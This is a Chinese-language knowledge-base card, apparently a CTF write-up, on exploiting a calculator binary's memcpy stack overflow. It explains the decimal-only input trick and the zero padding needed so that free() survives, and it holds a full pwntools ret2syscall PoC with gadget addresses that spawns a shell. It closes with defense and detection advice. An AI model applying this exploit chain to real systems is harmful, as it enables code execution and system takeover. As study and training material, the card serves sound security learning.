---
id: binary-pwn-stack-calc-result-memcpy-overflow-decimal-int-ret2syscall-data-binsh
title: 计算器程序把最多 255 个整数运算结果 memcpy 到栈上 v5（长度 4*n 可控）造成 dword 级栈溢出：输入只能经 scanf 读十进制整数（用 x+0 的结果写入任意 dword），memcpy 后还要 free(v7) 所以 padding 必须填 0，静态 i386 NX 下用 pop edx/pop eax/mov [edx],eax 在 .data 拼 /bin//sh 再 xor+11 次 inc eax 后 int 0x80
type: scenario
domain: binary
path: binary/pwn/stack
technique: calc-result-memcpy-overflow-decimal-dword-ret2syscall-data-binsh
tags:
- pwn
- stack-overflow
- rop
- ret2syscall
- memcpy
- i386
- static-linking
- nx
- execve
- int-0x80
- decimal-input
- writable-data
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1495
  verified_at: '2026-12-22T00:28:05+08:00'
  notes: 已对照原文与 7 张截图核对计算器结果数组 memcpy 栈溢出、十进制整数输入（ctypes.c_int32 转换）、free 前 padding 归零、ret2syscall 自建 /bin//sh 写 .data 的机制与 gadget 地址一致；padding 16 与反编译帧 14 dword 出入已在卡内注明；未在本机复跑
url: /docs/binary/pwn/stack/binary-pwn-stack-calc-result-memcpy-overflow-decimal-int-ret2syscall-data-binsh/
draft: false
kb_aliases:
- 计算器结果数组 memcpy 栈溢出
- 整数运算结果 memcpy 到栈缓冲区
- 只能输十进制整数的栈溢出 payload
- x+0 把任意 dword 送进结果数组
- ctypes.c_int32 转带符号十进制
- 前 16 个 0 保证 free(v7) 正常
- .data 自建 /bin//sh 的 ret2syscall
- xor eax 加 11 次 inc eax 凑 execve 号
---

## 一句话结论

一个计算器程序把每次加减乘除的结果依次存进 `malloc(4*n)` 的堆数组（n 由用户选，4..255），选「Save」时 `memcpy(&v5, v7, 4*n)` 把整个结果数组拷进栈上仅 40 字节的局部缓冲区 v5，形成长度可控的 dword 级栈溢出；由于输入只能经 `scanf("%u")` 读十进制整数并经运算落入结果数组，payload 的每个 dword 要作为一次「x+0」的运算结果送入（十六进制值先转十进制，必要时用 `ctypes.c_int32(v).value`）；又因 memcpy 之后还有 `free(v7)`，padding 必须填 0 让被覆盖的 v7 变 NULL；目标静态链接 i386、NX、无 canary、无 PIE，用 ROPgadget 找到 `pop edx` / `pop eax` / `mov dword ptr [edx], eax` 把 `"/bin//sh\0"` 分三次写进 `.data`，再摆 `ebx`/`ecx`/`edx`、`xor eax,eax` + 11 次 `inc eax` 得 execve 调用号 11，`int 0x80` 取 shell。

## 原理

- **溢出点（反编译 main）**：`scanf("%d", &v6)` 读次数，`if (v6 <= 3 || v6 > 255) exit(-1)`；`v7 = malloc(4 * v6)`；循环里 `PrintMenu(); scanf("%d", &v4)`，case 1/2/3/4 分别调 `Add()/Sub()/Mul()/Div()` 后执行 `*(_DWORD *)(v7 + 4 * v8) = ResultAdd;` 并 `++v8`；case 5 执行 `memcpy(&v5, v7, 4 * v6); free(v7); return 0;`。v5 是栈上局部（IDA 标注 `[ebp-34h]`，其后紧跟 `v6 [ebp-Ch]`、`v7 [ebp-8h]`、`v8 [ebp-4h]`、saved ebp、返回地址），memcpy 长度最大 4×255=1020 字节，直接把结果数组线性盖过返回地址。
- **输入即 dword**：`Add()` 为 `printf("input the integer x:"); scanf("%u", &v2); printf("input the integer y:"); scanf("%u", &v1); ResultAdd = v2 + v1;`。令 y=0、x=目标 dword 的十进制值，结果数组对应槽位就被写成该 dword。程序只认十进制整数（不能直接输十六进制串），所以把 gadget 地址与字符串 dword 用 `str(ctypes.c_int32(v).value)` 转成十进制字符串发送；高位为 1 的值经 `c_int32` 变成负数，配合 `%u`（strtoul 接受符号并回绕）仍表示同一 32 位位型。
- **字符串的小端 dword 换算**：想往内存写 `"/bin"`（字节 2f 62 69 6e），dword 应为 `0x6e69622f`；等价于把 4 字符反序成 `"nib/"` 再取 ASCII 十六进制（原文 `eval('0x' + binascii.b2a_hex('nib/'))`、`binascii.b2a_hex('hs//')`=`0x68732f2f`）。用 `pop edx; ret` + `pop eax; ret` + `mov dword ptr [edx], eax; ret` 写 `.data`、`.data+4`，再用 `xor eax,eax` + 同一个 mov gadget 在 `.data+8` 写 0 → `"/bin//sh\0"`。
- **为什么 padding 必须为 0**：memcpy 覆盖的不只是返回地址，还先盖过 v5 之后的局部变量 v6/v7/v8 与 saved ebp；而 memcpy 之后紧接着 `free(v7)`，若 v7 被 ROP 值污染，free 会因非法指针崩溃。所以返回地址之前的占位结果必须填 0（`free(NULL)` 无操作；被清零的 saved ebp 在 `leave` 后也不再使用）。按原文说法「前十六次计算的结果必须为 0」，之后才是 ROP 链（注意：按反编译图 v5 在 ebp-34h 推算到返回地址为 14 个 dword，与 16 个 0 的写法有出入，见 PoC 注释，实际以目标二进制为准）。
- **保护与 ROP**：`checksec` 显示 i386-32-little、Partial RELRO、No canary found、NX enabled、No PIE (0x8048000)；函数窗口满是 `_IO_*` 等符号，说明静态链接；原文 exp 未使用现成的 `system`/`"/bin/sh"`，而是用 ROPgadget 自建字符串。用 ROPgadget 搜索得到：`pop edx ; ret`=0x0806ed0a、`pop eax ; ret`=0x080bb406、`mov dword ptr [edx], eax ; ret`=0x080a1dad、`pop ebx ; ret`=0x080481c9、`pop ecx ; pop ebx ; ret`=0x0806ed31、`xor eax, eax ; ret`=0x08054730、`inc eax ; ret`=0x0807b75f、`int 0x80`=0x08049781、`.data`=0x080ea060。
- **execve 系统调用**：i386 下 `int 0x80` 用 eax 放调用号（execve=11）、ebx=filename、ecx=argv、edx=envp。原文用 `pop ebx` 取 `.data`；`pop ecx; pop ebx` 依次弹出 ecx=`.data+8`（该处 dword 已为 0，相当于 argv 首元素为 NULL）、ebx=`.data`（原文注释称该值为 padding without overwrite ebx，实际它同时把 ebx 设回 `.data`）；`pop edx` 取 `.data+8`；`xor eax,eax` 后 11 次 `inc eax` 得 eax=11；最后 `int 0x80` 执行 `execve("/bin//sh", {NULL}, {NULL})`（Linux 允许 argv/envp 为空）。

## 触发条件

- 32 位（i386）静态链接 ELF，NX 开启、无 canary、无 PIE（Partial RELRO）；原文 exp 未依赖现成的 `system` 或 `"/bin/sh"` 字符串（自建字符串）。
- 存在把「用户可影响的整数结果数组」整体 `memcpy` 到定长栈缓冲区的路径，且拷贝长度由用户输入（本例 n∈[4,255] → 4..1020 字节）控制。
- 输入通道是 `scanf` 十进制整数，且每轮运算结果（如 x+y、y=0）会原样写进该数组 → 每个 dword 可控。
- memcpy 之后还有对被覆盖局部指针的 `free(v7)` 等调用 → padding 必须让这些变量为合法值（0/NULL）。
- 二进制中存在 `pop edx; ret`、`pop eax; ret`、`mov [edx], eax; ret`、`pop ebx; ret`、`pop ecx; pop ebx; ret`、`xor eax,eax; ret`、`inc eax; ret`、`int 0x80` 等 gadget，且有可写段（`.data`）。

## 利用步骤

1. 审计/运行：n 必须 4..255（否则 `wrong input!` 退出）；每次菜单选 1（Add），依次输入 x、y，结果 `x+y` 写入堆数组 `v7 + 4*v8`；选 5 触发 `memcpy(&v5, v7, 4*n)` 然后 `free(v7)`、`return 0`。
2. 先送 padding：按原文送 16 个「0 结果」（x=0,y=0），让覆盖路径上被压到的局部指针（尤其供 `free(v7)` 用的 v7）为 0，`free(NULL)` 不崩；同时把 saved ebp 清 0（`leave` 后无人再用）。
3. 计算 ROP 链各 dword 的十进制：gadget 地址直接十进制；字符串按 4 字节小端 dword（`/bin`→0x6e69622f、`//sh`→0x68732f2f），高位置 1 时用 `ctypes.c_int32(v).value` 得负数十进制（配合 `%u` 回绕）。
4. 依次以「选 1 → x=该 dword → y=0」把链送完：写 `"/bin//sh\0"` 到 `.data` → `pop ebx=.data` → `pop ecx; pop ebx` 取 ecx=`.data+8`、ebx=`.data` → `pop edx=.data+8` → `xor eax,eax` → `inc eax` ×11 → `int 0x80`。
5. 发 5（Save the result）触发 memcpy 与返回，进入 `execve("/bin//sh", ...)`，`io.interactive()` 得 shell。

## PoC

```python
from pwn import *
import ctypes as ct

context(arch='i386', os='linux')
io = process('./calc')            # 该计算器程序

pop_edx     = 0x0806ed0a          # pop edx ; ret
pop_eax     = 0x080bb406          # pop eax ; ret
mov_edx_eax = 0x080a1dad          # mov dword ptr [edx], eax ; ret
pop_ebx     = 0x080481c9          # pop ebx ; ret
pop_ecx_ebx = 0x0806ed31          # pop ecx ; pop ebx ; ret
xor_eax     = 0x08054730          # xor eax, eax ; ret
inc_eax     = 0x0807b75f          # inc eax ; ret
int_0x80    = 0x08049781          # int 0x80
data        = 0x080ea060          # .data

# 字符串 dword：内存要 "/bin" → 0x6e69622f（原文取反序 "nib/" 的 hex）
#             内存要 "//sh" → 0x68732f2f（原文取反序 "hs//" 的 hex）
chain  = [pop_edx, data,   pop_eax, u32(b'/bin'), mov_edx_eax]
chain += [pop_edx, data+4, pop_eax, u32(b'//sh'), mov_edx_eax]
chain += [pop_edx, data+8, xor_eax, mov_edx_eax]       # .data+8 写 0 结尾
chain += [pop_ebx, data]                               # ebx = "/bin//sh"
chain += [pop_ecx_ebx, data+8, data]                   # ecx = .data+8, ebx = .data
chain += [pop_edx, data+8]                             # edx = .data+8
chain += [xor_eax] + [inc_eax] * 11                    # eax = 11 (execve)
chain += [int_0x80]

io.recvuntil(b'How many times do you want to calculate:')
io.sendline(b'255')

def calc(v):
    io.recvuntil(b'5 Save the result\n')
    io.sendline(b'1')                                  # 1 Add
    io.recvuntil(b'input the integer x:')
    io.sendline(str(ct.c_int32(v).value).encode())     # 只能输十进制整数
    io.recvuntil(b'input the integer y:')
    io.sendline(b'0')                                  # y=0 → x+y = v

for _ in range(16):        # padding 全 0：让被覆盖的 v7=NULL，free(v7) 不崩（原文用 16 个，见下方说明）
    calc(0)
for v in chain:            # 每个 dword 作为一次运算结果落入 v7 数组
    calc(v)

io.recvuntil(b'5 Save the result\n')
io.sendline(b'5')          # memcpy(&v5, v7, 4*255) → 覆盖返回地址进 ROP
io.interactive()
```

说明：原文的 padding 为 16 个 0 结果；按其反编译图（v5 在 ebp-34h，经过 v6/v7/v8、saved ebp 到返回地址为 14 个 dword）与 16 有 2 个 dword 出入，可能是编译细节或另一版二进制，复现时应先用 pattern/调试核对偏移，并保证覆盖 v7 的槽位为 0。本卡仅按原文步骤整理，未在本机复跑。

## 变体与关联

- 同型「32 位静态链接无 /bin/sh 的 ret2syscall 自建字符串」：[[binary-pwn-stack-ret2syscall-32bit-mov-write-bss-binsh]]（用 `mov dword ptr [eax], edx` 写 `.bss`、`pop eax` 直接取 11）；[[binary-pwn-stack-ret2syscall-32bit]]（用 `read`/`gets` 把字符串写进 `.bss` 的通用 ret2syscall）。
- 变体：拿不到 `mov [edx], eax` 写 gadget 时，改用 `read(0, .bss, 8)` 或 `gets` 链把 `"/bin//sh"` 读到可写段；eax=11 也可直接 `pop eax`。
- 变体：输入通道改成 `%d` 有符号读入时，高位为 1 的 dword 必须用负数（`ctypes.c_int32(v).value`）；若程序做非负校验，则需拆位/加法补偿。
- 变体：若 `free(v7)` 在 memcpy 之前（或溢出不经过局部指针），则不需要 padding 清零约束，链可直接从返回地址开始。
- 边界：memcpy 长度 4*n 会把数组里未写入的堆残留字节也拷上栈；只要 ROP 链在到达 `int 0x80` 前不返回就不影响，但崩在链中途时需留意残留值。

## 检测与防御

- 防御：对 `memcpy(&dest, src, 4 * n)` 这类长度来自用户输入的调用做上界检查（`n <= sizeof(v5)/sizeof(int)`）；结果数组改为定长或有界切片；开启 stack canary / PIE / Full RELRO；对输入次数做严格范围校验并在拷贝前校验。
- 检测：静态审计中搜「先 `malloc(4*n)` 收集整数结果、后 `memcpy(&local, heap, 4*n)`、紧接 `free(heap)`」模式；ROP 防护层面检索静态二进制里的 `mov [reg], reg; ret` + `int 0x80` 组合；运行时监控异常 `int 0x80`（execve）从栈中地址发起的调用。
- 日志/调试线索：运行输出出现 `input the integer x:`/`input the integer y:` 大量重复且 x 为巨大十进制数或负数，随后进程 execve 到 shell。
